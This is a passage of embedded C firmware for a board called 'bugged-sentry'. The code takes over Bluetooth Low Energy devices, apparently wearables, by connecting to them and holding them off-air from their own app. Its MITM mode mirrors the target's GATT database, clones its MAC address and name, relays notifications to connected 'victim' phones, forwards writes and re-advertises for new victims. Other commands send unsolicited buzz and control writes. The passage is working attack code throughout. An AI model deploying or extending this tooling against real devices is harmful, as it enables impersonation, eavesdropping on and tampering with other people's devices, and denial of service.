	ARG_UNUSED(err); ARG_UNUSED(params);
	if (data && set_cursor < N_SET) {
		uint8_t room = sizeof(set_raw[0]) - set_rawlen[set_cursor], n = MIN(length, room);
		memcpy(set_raw[set_cursor] + set_rawlen[set_cursor], data, n); set_rawlen[set_cursor] += n;
		return BT_GATT_ITER_CONTINUE;
	}
	set_cursor++; set_read_next(conn);   /* this characteristic is done; read the next */
	return BT_GATT_ITER_STOP;
}
static void set_read_next(struct bt_conn *conn)
{
	while (set_cursor < N_SET) {
		set_rawlen[set_cursor] = 0;
		memset(&set_rp, 0, sizeof(set_rp));
		set_rp.func = set_read_cb; set_rp.handle_count = 0;   /* 0 = read by UUID */
		set_rp.by_uuid.uuid = set_uuids[set_cursor];
		set_rp.by_uuid.start_handle = 0x0001; set_rp.by_uuid.end_handle = 0xffff;
		if (!bt_gatt_read(conn, &set_rp)) return;   /* in flight; cb advances */
		set_cursor++;   /* read start failed (char absent): skip it */
	}
	sentry_notify_info();
	set_busy = false;   /* chain complete */
}
static void read_settings(void)
{
	if (!tgt_conn) { LOG_WRN("read settings: take over a device first"); return; }
	if (set_busy) { LOG_WRN("read settings: already in flight"); return; }   /* no re-entrant 0x08 */
	set_busy = true;
	for (int i = 0; i < N_SET; i++) set_rawlen[i] = 0;
	set_cursor = 0; set_read_next(tgt_conn);
}

/* Discovery for a one-shot write (buzz or control) must wait for the link to
 * settle; discovering inline in connected() races the GATT/PHY bring-up and
 * intermittently returns "not found" (seen live: first write succeeded, repeats
 * fast-failed). The MITM path already defers its discovery for the same reason.
 * Deferred by ~1.2s via this work, branching on the pending action. */
static void tgt_disc_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!tgt_conn) return;
	hdisc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
	hdisc.start_handle = 0x0001; hdisc.end_handle = 0xffff;
	if (tgt_act == ACT_BUZZ) {
		hdisc.uuid = &haptic_char_uuid.uuid; hdisc.func = hdisc_cb;
		if (bt_gatt_discover(tgt_conn, &hdisc)) fire_buzz(tgt_conn, OMI_HAPTIC_FALLBACK);
	} else if (tgt_act == ACT_CTRL) {
		hdisc.uuid = &ctrl_char_uuid.uuid; hdisc.func = cdisc_cb;
		if (bt_gatt_discover(tgt_conn, &hdisc))
			bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
	}
}
static K_WORK_DELAYABLE_DEFINE(tgt_disc_work, tgt_disc_work_handler);

static void cmd_target(const bt_addr_le_t *addr, enum tgt_action act)
{
	if (tgt_conn) { LOG_WRN("already acting on a target; RELEASE first"); return; }
	tgt_act = act;
	bt_addr_le_copy(&tgt_addr, addr);
	haptic_handle = 0;
	if (act == ACT_MITM) {   /* clone advertises the target's name; grab it from the detection */
		struct seen_dev *sd = find_seen(addr);
		if (sd && sd->name[0]) { strncpy(target_name, sd->name, sizeof(target_name) - 1);
					 target_name[sizeof(target_name) - 1] = '\0'; }
		else target_name[0] = '\0';
	}
	bt_le_scan_stop();   /* pause observing while we occupy */
	int e = bt_conn_le_create(addr, BT_CONN_LE_CREATE_CONN, BT_LE_CONN_PARAM_DEFAULT, &tgt_conn);
	if (e) {
		LOG_WRN("occupy connect failed (%d); resume scanning", e);
		tgt_conn = NULL; tgt_act = ACT_NONE;
		bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	}
}

static void cmd_release(void)
{
	buzz_latch_stop();
	if (tgt_conn) {
		LOG_INF("releasing held target");
		bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
	}
}

/* =====================================================================
 * MITM mode (folded in from bugged-out-mitm): occupy a target, mirror its full
 * GATT, clone its identity on a SECOND ext-adv set (so the control set keeps
 * running and you never lose your side-channel), and relay notifications / cache
 * reads / forward writes. Triggered by the MITM command (0x05) via ACT_MITM.
 * ===================================================================== */
#define MAX_SVCS   16
#define MAX_CHARS  48
#define MAX_ATTRS  (MAX_SVCS + MAX_CHARS * 3)
#define CACHE_LEN  64
#define IMPOSTOR_ID 1
#ifndef DIAG_RANDOM_CLONE
#define DIAG_RANDOM_CLONE 0   /* 0 = clone the real target MAC (field); 1 = random (bench) */
#endif

struct disc_char { struct bt_uuid_128 uuid; uint16_t value_handle; uint8_t properties;
	const struct bt_gatt_attr *mirror_value; uint8_t cache[CACHE_LEN]; uint16_t cache_len; bool cache_valid; };
struct disc_svc  { struct bt_uuid_128 uuid; uint16_t start_handle; uint16_t end_handle; };
static struct disc_svc svcs[MAX_SVCS];
static struct disc_char chars[MAX_CHARS];
static int n_svcs, n_chars;
static const struct bt_uuid_16 u_primary = BT_UUID_INIT_16(BT_UUID_GATT_PRIMARY_VAL);
static const struct bt_uuid_16 u_chrc    = BT_UUID_INIT_16(BT_UUID_GATT_CHRC_VAL);
static const struct bt_uuid_16 u_ccc     = BT_UUID_INIT_16(BT_UUID_GATT_CCC_VAL);
static struct bt_gatt_attr attr_pool[MAX_ATTRS];
static struct bt_gatt_chrc chrc_pool[MAX_CHARS];
static struct _bt_gatt_ccc ccc_pool[MAX_CHARS];
static struct bt_gatt_service svc_pool[MAX_SVCS];
static bool mirror_built;
static int mirror_ok, mirror_fail;
static uint8_t adv_svc_uuid[16];
static uint8_t impostor_id = BT_ID_DEFAULT;
static struct bt_conn *victim_conn;         /* a victim phone on our clone (IMPOSTOR_ID) */
static struct bt_le_ext_adv *clone_adv;
static struct bt_le_ext_adv *ctrl_adv;      /* the control set (defined with start_sentry_adv) */
static uint32_t relay_rx, relay_fwd, relay_drop, n_cached, fwd_writes;

static void dump_local_gatt(void);

static ssize_t mirror_read(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			   void *buf, uint16_t len, uint16_t offset)
{
	struct disc_char *c = attr->user_data;
	if (c && c->cache_valid)
		return bt_gatt_attr_read(conn, attr, buf, len, offset, c->cache, c->cache_len);
	return bt_gatt_attr_read(conn, attr, buf, len, offset, NULL, 0);
}

static struct bt_gatt_write_params fwd_wp;
static uint8_t fwd_buf[CACHE_LEN];
static bool fwd_busy;
static uint32_t fwd_wr_err;
static void fwd_write_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_write_params *params)
{ ARG_UNUSED(conn); ARG_UNUSED(params); fwd_busy = false; if (err) { fwd_wr_err++; LOG_WRN("fwd write err %u", err); } }

static struct bt_gatt_read_params verify_rp;
static uint16_t verify_handle;
static uint8_t verify_read_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_read_params *params,
			      const void *data, uint16_t length)
{
	ARG_UNUSED(conn); ARG_UNUSED(params);
	if (data && length) {
		char hex[33] = {0}; uint16_t n = length < 16 ? length : 16;
		for (uint16_t i = 0; i < n; i++) sprintf(hex + 2 * i, "%02x", ((const uint8_t *)data)[i]);
		LOG_INF("write-forward VERIFIED: target h=0x%04x now reads 0x%s", verify_handle, hex);
		return BT_GATT_ITER_CONTINUE;
	}
	if (err) LOG_WRN("verify read h=0x%04x err %u", verify_handle, err);
	return BT_GATT_ITER_STOP;
}
static void verify_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!tgt_conn || !verify_handle) return;
	memset(&verify_rp, 0, sizeof(verify_rp));
	verify_rp.func = verify_read_cb; verify_rp.handle_count = 1;
	verify_rp.single.handle = verify_handle; verify_rp.single.offset = 0;
	int e = bt_gatt_read(tgt_conn, &verify_rp);
	if (e) LOG_WRN("verify read start failed (%d)", e);
}
static K_WORK_DEFINE(verify_work, verify_work_handler);

static ssize_t mirror_write(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			    const void *buf, uint16_t len, uint16_t offset, uint8_t flags)
{
	ARG_UNUSED(conn); ARG_UNUSED(flags);
	struct disc_char *c = attr->user_data;
	if (offset != 0) return BT_GATT_ERR(BT_ATT_ERR_INVALID_OFFSET);
	if (!tgt_conn || !c) return len;
	int err;
	if (c->properties & BT_GATT_CHRC_WRITE_WITHOUT_RESP) {
		err = bt_gatt_write_without_response(tgt_conn, c->value_handle, buf, len, false);
	} else if (!fwd_busy && len <= sizeof(fwd_buf)) {
		fwd_busy = true; memcpy(fwd_buf, buf, len);
		fwd_wp.func = fwd_write_cb; fwd_wp.handle = c->value_handle; fwd_wp.offset = 0;
		fwd_wp.data = fwd_buf; fwd_wp.length = len;
		err = bt_gatt_write(tgt_conn, &fwd_wp); if (err) fwd_busy = false;
	} else {
		err = bt_gatt_write_without_response(tgt_conn, c->value_handle, buf, len, false);
	}
	if (err) { fwd_wr_err++; LOG_WRN("fwd write h=0x%04x failed (%d)", c->value_handle, err); }
	else { fwd_writes++; verify_handle = c->value_handle; k_work_submit(&verify_work); }
	return len;
}
static void mirror_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ ARG_UNUSED(attr); LOG_INF("victim %s a mirrored characteristic", value ? "subscribed to" : "unsubscribed from"); }

struct relay_sub { struct bt_gatt_subscribe_params sp; struct bt_gatt_discover_params dp; int char_idx; };
static struct relay_sub subs[MAX_CHARS];
static int n_subs, n_cand, sub_cursor;
static int relay_cand[MAX_CHARS];
static void relay_subscribe_next(struct bt_conn *conn);
static uint8_t relay_notify_cb(struct bt_conn *conn, struct bt_gatt_subscribe_params *params,
			       const void *data, uint16_t length)
{
	ARG_UNUSED(conn);
	if (!data) return BT_GATT_ITER_STOP;
	struct relay_sub *rs = CONTAINER_OF(params, struct relay_sub, sp);
	struct disc_char *c = &chars[rs->char_idx];
	relay_rx++;
	if (victim_conn && c->mirror_value) {
		if (bt_gatt_notify(victim_conn, c->mirror_value, data, length)) relay_drop++;
		else relay_fwd++;
	}
	return BT_GATT_ITER_CONTINUE;
}
static void relay_subscribed_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_subscribe_params *params)
{
	struct relay_sub *rs = CONTAINER_OF(params, struct relay_sub, sp);
	if (err) LOG_WRN("relay CCC write char[%d] failed (%d)", rs->char_idx, err);
	else { LOG_INF("relay active on target h=0x%04x", params->value_handle); n_subs++; }
	sub_cursor++; relay_subscribe_next(conn);
}
static void relay_subscribe_next(struct bt_conn *conn)
{
	while (sub_cursor < n_cand) {
		int c = relay_cand[sub_cursor];
		struct relay_sub *rs = &subs[sub_cursor];
		memset(rs, 0, sizeof(*rs));
		rs->char_idx = c;
		rs->sp.notify = relay_notify_cb; rs->sp.subscribe = relay_subscribed_cb;
		rs->sp.value_handle = chars[c].value_handle; rs->sp.ccc_handle = 0;
		rs->sp.end_handle = 0xffff; rs->sp.disc_params = &rs->dp;
		rs->sp.value = (chars[c].properties & BT_GATT_CHRC_INDICATE) ? BT_GATT_CCC_INDICATE : BT_GATT_CCC_NOTIFY;
		int err = bt_gatt_subscribe(conn, &rs->sp);
		if (!err || err == -EALREADY) return;
		LOG_WRN("relay subscribe char[%d] failed (%d); skip", c, err);
		sub_cursor++;
	}
	LOG_INF("relay: %d/%d target subscriptions active", n_subs, n_cand);
}
static void relay_subscribe(struct bt_conn *conn)
{
	n_subs = 0; relay_fwd = 0; relay_drop = 0; relay_rx = 0; n_cand = 0; sub_cursor = 0;
	for (int c = 0; c < n_chars && n_cand < MAX_CHARS; c++) {
		uint8_t pr = chars[c].properties;
		if (!(pr & (BT_GATT_CHRC_NOTIFY | BT_GATT_CHRC_INDICATE))) continue;
		if (!chars[c].mirror_value) continue;
		relay_cand[n_cand++] = c;
	}
	LOG_INF("relay: %d notify chars to subscribe", n_cand);
	relay_subscribe_next(conn);
}

static struct bt_gatt_read_params cache_rp;
static int cache_cand[MAX_CHARS], n_cache_cand, cache_cursor;
static void cache_read_next(struct bt_conn *conn);
static uint8_t cache_read_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_read_params *params,
			     const void *data, uint16_t length)
{
	ARG_UNUSED(params);
	struct disc_char *dc = &chars[cache_cand[cache_cursor]];
	if (data) {
		uint16_t room = sizeof(dc->cache) - dc->cache_len, n = MIN(length, room);
		memcpy(dc->cache + dc->cache_len, data, n); dc->cache_len += n;
		return BT_GATT_ITER_CONTINUE;
	}
	if (!err) { dc->cache_valid = true; n_cached++; }
	cache_cursor++; cache_read_next(conn);
	return BT_GATT_ITER_STOP;
}
static void cache_read_next(struct bt_conn *conn)
{
	while (cache_cursor < n_cache_cand) {
		struct disc_char *dc = &chars[cache_cand[cache_cursor]];
		dc->cache_len = 0; dc->cache_valid = false;
		memset(&cache_rp, 0, sizeof(cache_rp));
		cache_rp.func = cache_read_cb; cache_rp.handle_count = 1;
		cache_rp.single.handle = dc->value_handle; cache_rp.single.offset = 0;
		if (!bt_gatt_read(conn, &cache_rp)) return;
		cache_cursor++;
	}
	LOG_INF("MITM: cached %u readable chars", n_cached);
	if (conn) relay_subscribe(conn);
}
static void cache_reads(struct bt_conn *conn)
{
	n_cache_cand = 0; cache_cursor = 0; n_cached = 0;
	for (int c = 0; c < n_chars && n_cache_cand < MAX_CHARS; c++) {
		if (!(chars[c].properties & BT_GATT_CHRC_READ)) continue;
		if (!chars[c].mirror_value) continue;
		chars[c].cache_valid = false; chars[c].cache_len = 0;
		cache_cand[n_cache_cand++] = c;
	}
	cache_read_next(conn);
}

static bool is_std_service(const struct bt_uuid *u)
{ return u->type == BT_UUID_TYPE_16 && (BT_UUID_16(u)->val == 0x1800 || BT_UUID_16(u)->val == 0x1801); }

static void build_mirror(void)
{
	int ai = 0, ci = 0;
	adv_svc_uuid[0] = 0; adv_svc_uuid[1] = 0; mirror_ok = 0; mirror_fail = 0;
	for (int s = 0; s < n_svcs; s++) {
		struct bt_uuid *suuid = &svcs[s].uuid.uuid;
		if (is_std_service(suuid)) continue;
		if (ai >= MAX_ATTRS) break;   /* no room for even the primary-service attr: stop */
		int svc_start = ai;
		if (adv_svc_uuid[0] == 0 && adv_svc_uuid[1] == 0 && suuid->type == BT_UUID_TYPE_128)
			memcpy(adv_svc_uuid, svcs[s].uuid.val, 16);
		attr_pool[ai++] = (struct bt_gatt_attr){ .uuid = (const struct bt_uuid *)&u_primary,
			.perm = BT_GATT_PERM_READ, .read = bt_gatt_attr_read_service, .user_data = suuid };
		for (int c = 0; c < n_chars && ai + 3 <= MAX_ATTRS && ci < MAX_CHARS; c++) {
			if (chars[c].value_handle <= svcs[s].start_handle || chars[c].value_handle > svcs[s].end_handle) continue;
			uint8_t pr = chars[c].properties;
			chrc_pool[ci] = (struct bt_gatt_chrc){ .uuid = &chars[c].uuid.uuid, .value_handle = 0, .properties = pr };
			attr_pool[ai++] = (struct bt_gatt_attr){ .uuid = (const struct bt_uuid *)&u_chrc,
				.perm = BT_GATT_PERM_READ, .read = bt_gatt_attr_read_chrc, .user_data = &chrc_pool[ci] };
			uint16_t perm = 0;
			if (pr & BT_GATT_CHRC_READ) perm |= BT_GATT_PERM_READ;
			if (pr & (BT_GATT_CHRC_WRITE | BT_GATT_CHRC_WRITE_WITHOUT_RESP)) perm |= BT_GATT_PERM_WRITE;
			int val_idx = ai;
			attr_pool[ai++] = (struct bt_gatt_attr){ .uuid = &chars[c].uuid.uuid, .perm = perm,
				.read = mirror_read, .write = mirror_write, .user_data = &chars[c] };
			chars[c].mirror_value = &attr_pool[val_idx];
			if (pr & (BT_GATT_CHRC_NOTIFY | BT_GATT_CHRC_INDICATE)) {
				memset(&ccc_pool[ci], 0, sizeof(ccc_pool[ci]));
				ccc_pool[ci].cfg_changed = mirror_ccc_changed;
				attr_pool[ai++] = (struct bt_gatt_attr){ .uuid = (const struct bt_uuid *)&u_ccc,
					.perm = BT_GATT_PERM_READ | BT_GATT_PERM_WRITE, .read = bt_gatt_attr_read_ccc,
					.write = bt_gatt_attr_write_ccc, .user_data = &ccc_pool[ci] };
			}
			ci++;
		}
		svc_pool[s].attrs = &attr_pool[svc_start]; svc_pool[s].attr_count = ai - svc_start;
		if (bt_gatt_service_register(&svc_pool[s])) { mirror_fail++; svc_pool[s].attrs = NULL; }
		else mirror_ok++;
	}
	for (int i = 0; i < ai; i++)
		if (attr_pool[i].read == bt_gatt_attr_read_chrc && i + 1 < ai) {
			struct bt_gatt_chrc *ch = attr_pool[i].user_data; ch->value_handle = attr_pool[i + 1].handle;
		}
	mirror_built = true;
	LOG_INF("mirror built: %d attrs, %d svcs ok, %d failed", ai, mirror_ok, mirror_fail);
	dump_local_gatt();
}
static uint8_t dump_cb(const struct bt_gatt_attr *attr, uint16_t handle, void *ud)
{ int *n = ud; (*n)++; ARG_UNUSED(attr); ARG_UNUSED(handle); return BT_GATT_ITER_CONTINUE; }
static void dump_local_gatt(void)
{ int n = 0; bt_gatt_foreach_attr(0x0001, 0xffff, dump_cb, &n); LOG_INF("local GATT DB: %d attrs", n); }

static void teardown_mirror(void)
{
	for (int s = 0; s < MAX_SVCS; s++)
		if (svc_pool[s].attrs) { bt_gatt_service_unregister(&svc_pool[s]); svc_pool[s].attrs = NULL; }
	mirror_built = false; n_svcs = 0; n_chars = 0;
}

/* clone the target identity onto IMPOSTOR_ID and advertise it as a SECOND
 * ext-adv set, running alongside the control set. */
static void clone_addr(void)
{
	if (clone_adv) bt_le_ext_adv_stop(clone_adv);
	int id;
	if (impostor_id == BT_ID_DEFAULT) {
		/* First clone: bt_id_reset needs the identity to already exist, and the
		 * boot-time create is unreliable, so create the 2nd identity here
		 * carrying the target's own address directly. Reuse id 1 if it is
		 * already there. */
		bt_addr_le_t ids[CONFIG_BT_ID_MAX]; size_t n = CONFIG_BT_ID_MAX;
		bt_id_get(ids, &n);
#if DIAG_RANDOM_CLONE
		id = (n >= 2) ? bt_id_reset(IMPOSTOR_ID, NULL, NULL) : bt_id_create(NULL, NULL);
#else
		id = (n >= 2) ? bt_id_reset(IMPOSTOR_ID, &tgt_addr, NULL) : bt_id_create(&tgt_addr, NULL);
#endif
	} else {
#if DIAG_RANDOM_CLONE
		id = bt_id_reset(impostor_id, NULL, NULL);
#else
		id = bt_id_reset(impostor_id, &tgt_addr, NULL);
#endif
	}
	if (id >= 0) { impostor_id = id; LOG_WRN("cloned target identity onto impostor id %d", id); }
	else LOG_WRN("identity clone failed (%d); clone will advertise on own address", id);
}
static void start_clone_adv(void)
{
	static uint8_t flags = BT_LE_AD_GENERAL | BT_LE_AD_NO_BREDR;
	struct bt_data ad[3]; int n = 0;
	ad[n++] = (struct bt_data){ .type = BT_DATA_FLAGS, .data_len = 1, .data = &flags };
	if (target_name[0]) ad[n++] = (struct bt_data){ .type = BT_DATA_NAME_COMPLETE,
		.data_len = strlen(target_name), .data = (const uint8_t *)target_name };
	if (adv_svc_uuid[0] || adv_svc_uuid[1]) ad[n++] = (struct bt_data){
		.type = BT_DATA_UUID128_ALL, .data_len = 16, .data = adv_svc_uuid };
	/* The nRF SoftDevice Controller will not hold a second connectable ext-adv
	 * set context alongside the control set while two links are up (start fails
	 * -ENOMEM), so keep exactly ONE adv-set object alive: delete the control set
	 * and (re)create the clone in its place. Deleting an advert never drops a
	 * live connection, so a control GATT link opened earlier stays up; fresh
	 * control access returns on release, or via the USB side-channel. */
	if (ctrl_adv) { bt_le_ext_adv_stop(ctrl_adv); bt_le_ext_adv_delete(ctrl_adv); ctrl_adv = NULL; }
	if (clone_adv) { bt_le_ext_adv_stop(clone_adv); bt_le_ext_adv_delete(clone_adv); clone_adv = NULL; }
	struct bt_le_adv_param p = BT_LE_ADV_PARAM_INIT(
		BT_LE_ADV_OPT_CONNECTABLE | BT_LE_ADV_OPT_USE_IDENTITY,
		BT_GAP_ADV_FAST_INT_MIN_2, BT_GAP_ADV_FAST_INT_MAX_2, NULL);
	p.id = impostor_id;
	int e = bt_le_ext_adv_create(&p, NULL, &clone_adv);
	if (e) { LOG_ERR("clone ext-adv create failed (%d)", e); return; }
	if (bt_le_ext_adv_set_data(clone_adv, ad, n, NULL, 0)) { LOG_WRN("clone set_data failed"); return; }
	e = bt_le_ext_adv_start(clone_adv, BT_LE_EXT_ADV_START_DEFAULT);
	if (e && e != -EALREADY) LOG_ERR("clone adv start failed (%d)", e);
	else LOG_WRN("advertising CLONE '%s' (impersonating the target; control advert paused)", target_name);
}
static void stop_clone_adv(void)
{
	if (clone_adv) { bt_le_ext_adv_stop(clone_adv); bt_le_ext_adv_delete(clone_adv); clone_adv = NULL; }
}

static void mirror_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!mirror_built) build_mirror();
	if (tgt_conn) cache_reads(tgt_conn);
	clone_addr();
	start_clone_adv();
}
static K_WORK_DELAYABLE_DEFINE(mirror_work, mirror_work_handler);

static struct bt_gatt_discover_params disc;
static uint8_t disc_chars_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr, struct bt_gatt_discover_params *params)
{
	ARG_UNUSED(params);
	if (!attr) { LOG_INF("discovery complete: %d svcs, %d chars", n_svcs, n_chars);
		k_work_schedule(&mirror_work, K_MSEC(200)); return BT_GATT_ITER_STOP; }
	const struct bt_gatt_chrc *chrc = attr->user_data;
	if (n_chars < MAX_CHARS) {
		struct disc_char *c = &chars[n_chars++];
		if (chrc->uuid->type == BT_UUID_TYPE_16) memcpy(&c->uuid, BT_UUID_16(chrc->uuid), sizeof(struct bt_uuid_16));
		else memcpy(&c->uuid, BT_UUID_128(chrc->uuid), sizeof(struct bt_uuid_128));
		c->value_handle = chrc->value_handle; c->properties = chrc->properties; c->mirror_value = NULL;
	}
	return BT_GATT_ITER_CONTINUE;
}
static void start_char_discovery(struct bt_conn *conn)
{
	disc.uuid = NULL; disc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
	disc.start_handle = 0x0001; disc.end_handle = 0xffff; disc.func = disc_chars_cb;
	if (bt_gatt_discover(conn, &disc)) LOG_ERR("char discovery failed");
}
static uint8_t disc_svcs_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr, struct bt_gatt_discover_params *params)
{
	ARG_UNUSED(params);
	if (!attr) { start_char_discovery(conn); return BT_GATT_ITER_STOP; }
	const struct bt_gatt_service_val *sv = attr->user_data;
	if (n_svcs < MAX_SVCS) {
		struct disc_svc *s = &svcs[n_svcs++];
		if (sv->uuid->type == BT_UUID_TYPE_16) memcpy(&s->uuid, BT_UUID_16(sv->uuid), sizeof(struct bt_uuid_16));
		else memcpy(&s->uuid, BT_UUID_128(sv->uuid), sizeof(struct bt_uuid_128));
		s->start_handle = attr->handle; s->end_handle = sv->end_handle;
	}
	return BT_GATT_ITER_CONTINUE;
}
static void start_discovery(struct bt_conn *conn)
{
	teardown_mirror();
	n_svcs = 0; n_chars = 0; mirror_built = false;
	LOG_INF("MITM: discovering target GATT ...");
	disc.uuid = NULL; disc.type = BT_GATT_DISCOVER_PRIMARY;
	disc.start_handle = 0x0001; disc.end_handle = 0xffff; disc.func = disc_svcs_cb;
	if (bt_gatt_discover(conn, &disc)) LOG_ERR("primary discovery failed");
}
static struct bt_gatt_exchange_params mtu_params;
static void mtu_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_exchange_params *params)
{ ARG_UNUSED(params); LOG_INF("MTU exchange err=%u, MTU=%u", err, bt_gatt_get_mtu(conn)); }
static void mitm_disc_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!tgt_conn) return;
	bt_gatt_exchange_mtu(tgt_conn, (mtu_params.func = mtu_cb, &mtu_params));
	start_discovery(tgt_conn);
}
static K_WORK_DELAYABLE_DEFINE(mitm_disc_work, mitm_disc_work_handler);

/* ===================================================================== */
/* Connection callbacks (phone on our GATT, and our target link)          */
/* ===================================================================== */
static int start_sentry_adv(void);
/* Restarting advertising from inside the disconnected() callback returns -EACCES
 * ("controller cannot resume connectable advertising"); defer it to a workqueue. */
static void adv_restart_work_handler(struct k_work *work);
static K_WORK_DELAYABLE_DEFINE(adv_restart_work, adv_restart_work_handler);

static void connected(struct bt_conn *conn, uint8_t err)
{
	struct bt_conn_info info; bt_conn_get_info(conn, &info);
	if (info.role == BT_CONN_ROLE_CENTRAL) {   /* our occupy link to a target */
		if (err) { LOG_WRN("target connect failed (%u)", err);
			   if (tgt_conn) { bt_conn_unref(tgt_conn); tgt_conn = NULL; }
			   tgt_act = ACT_NONE; sentry_notify_status();
			   bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb); return; }
		if (tgt_act == ACT_BUZZ || tgt_act == ACT_CTRL) {
			LOG_INF("occupied target; discovering %s char after settle",
				tgt_act == ACT_BUZZ ? "haptic" : "control");
			k_work_schedule(&tgt_disc_work, K_MSEC(1200));
		} else if (tgt_act == ACT_MITM) {   /* full MITM: mirror + clone + relay */
			LOG_WRN("MITM: occupied target; building mirror + clone");
			led_set(true, false, false);
			k_work_schedule(&mitm_disc_work, K_MSEC(1500));
			sentry_notify_status();
		} else {   /* ACT_HOLD: takeover, keep the target off-air until RELEASE */
			LOG_WRN("TAKEOVER: holding target (off-air to its own app) until RELEASE");
			led_set(true, false, false);
			sentry_notify_status();
		}
	} else {   /* peripheral: the browser (control, default id) OR a victim on the clone identity */
		if (err) return;
		/* a victim is a connection on the runtime clone identity; compare the actual id,
		 * not the IMPOSTOR_ID constant, and only once the clone identity exists. */
		if (impostor_id != BT_ID_DEFAULT && info.id == impostor_id) {
			victim_conn = bt_conn_ref(conn);
			LOG_WRN("VICTIM connected to the clone");
			sentry_notify_status();   /* MITM success: tell the browser a victim is on the clone */
		} else {
			phone_conn = bt_conn_ref(conn);
			LOG_INF("phone/browser connected to Sentry");
			led_set(false, false, true);
		}
	}
}

static void disconnected(struct bt_conn *conn, uint8_t reason)
{
	if (conn == tgt_conn) {
		LOG_INF("released target (%u); resume scanning", reason);
		bt_conn_unref(tgt_conn); tgt_conn = NULL; tgt_act = ACT_NONE;
		buzz_latch_stop(); set_busy = false;
		/* tear down any MITM: stop the clone advert + unregister the mirror */
		k_work_cancel_delayable(&tgt_disc_work);
		k_work_cancel_delayable(&mitm_disc_work);
		k_work_cancel_delayable(&mirror_work);
		stop_clone_adv();
		teardown_mirror();
		if (victim_conn) { bt_conn_disconnect(victim_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN); }
		led_set(false, phone_conn ? false : true, phone_conn ? true : false);
		bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
		/* bring the control advert back now the clone has freed the connectable slot */
		k_work_schedule(&adv_restart_work, K_MSEC(300));
		sentry_notify_status();
	} else if (conn == victim_conn) {
		LOG_INF("victim left the clone (%u)", reason);
		bt_conn_unref(victim_conn); victim_conn = NULL;
		sentry_notify_status();   /* victim gone: clear the MITM-success state in the browser */
		if (tgt_conn) start_clone_adv();   /* re-advertise the clone for the next victim */
	} else if (conn == phone_conn) {
		LOG_INF("phone/browser disconnected (%u)", reason);
		bt_conn_unref(phone_conn); phone_conn = NULL;
		det_subscribed = false; sta_subscribed = false;
		/* re-advertise off the callback context (inline returns -EACCES), but NOT
		 * while a MITM clone owns the single connectable slot; control comes back
		 * when the target is released. */
		if (tgt_act != ACT_MITM)
			k_work_schedule(&adv_restart_work, K_MSEC(200));
	}
}
BT_CONN_CB_DEFINE(conn_cbs) = { .connected = connected, .disconnected = disconnected };

/* ===================================================================== */
/* Advertise the Sentry service so a phone/browser can find us            */
/* ===================================================================== */
static const struct bt_data sentry_ad[] = {
	BT_DATA_BYTES(BT_DATA_FLAGS, BT_LE_AD_GENERAL | BT_LE_AD_NO_BREDR),
	BT_DATA(BT_DATA_UUID128_ALL, sentry_svc.val, 16),
};
static const struct bt_data sentry_sd[] = {
	BT_DATA(BT_DATA_NAME_COMPLETE, "bugged-sentry", 13),
};
/* Control advert as its own EXTENDED-ADV SET (legacy PDUs for phone/Web-Bluetooth
 * compatibility). Being a dedicated set means it can run alongside the clone's
 * advert (stage 2, a 2nd set on identity 1), so the control board stays
 * discoverable even while it is impersonating a target. */
static int start_sentry_adv(void)
{
	int err;
	if (!ctrl_adv) {
		struct bt_le_adv_param p = BT_LE_ADV_PARAM_INIT(
			BT_LE_ADV_OPT_CONNECTABLE,   /* legacy ADV_IND (no EXT_ADV opt) */
			BT_GAP_ADV_FAST_INT_MIN_2, BT_GAP_ADV_FAST_INT_MAX_2, NULL);
		err = bt_le_ext_adv_create(&p, NULL, &ctrl_adv);
		if (err) { LOG_WRN("ctrl ext-adv create failed (%d)", err); return err; }
		err = bt_le_ext_adv_set_data(ctrl_adv, sentry_ad, ARRAY_SIZE(sentry_ad),
					     sentry_sd, ARRAY_SIZE(sentry_sd));
		if (err) { LOG_WRN("ctrl ext-adv set_data failed (%d)", err); return err; }
	}
	err = bt_le_ext_adv_start(ctrl_adv, BT_LE_EXT_ADV_START_DEFAULT);
	if (err == -EALREADY) return 0;
	if (err) LOG_WRN("ctrl ext-adv start failed (%d); will retry", err);
	else LOG_INF("advertising 'bugged-sentry' (ext-adv set, legacy PDU)");
	return err;
}

/* deferred + self-retrying: the controller may refuse connectable adv for a few
 * hundred ms after a disconnect, so keep trying until it takes. */
static void adv_restart_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (start_sentry_adv() != 0)
		k_work_schedule(&adv_restart_work, K_MSEC(300));
}

/* USB console side-channel: guaranteed out-of-band control over the same CDC
 * console, independent of any BLE link. Lets you drive the board (and, crucially,
 * RELEASE a MITM) even if the BLE control connection is gone. Line-based:
 *   l / list            list detected devices with an index
 *   s / state           current mode + target
 *   m N / mitm N        full MITM on device index N
 *   t N / takeover N    hold device index N off-air
 *   b N / buzz N        buzz device index N
 *   r / release         release the held target
 *   c / clear           clear the detection table
 *   T<epoch>            set the board wall clock (so the detection log is timestamped)
 */
static void usb_target(int idx, uint8_t op)
{
	if (idx < 0 || idx >= MAX_SEEN || !seen[idx].used) { printk("usb: no device at index %d\n", idx); return; }
	uint8_t cmd[8]; cmd[0] = op; cmd[1] = seen[idx].addr.type;
	memcpy(&cmd[2], seen[idx].addr.a.val, 6);
	char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&seen[idx].addr, s, sizeof(s));
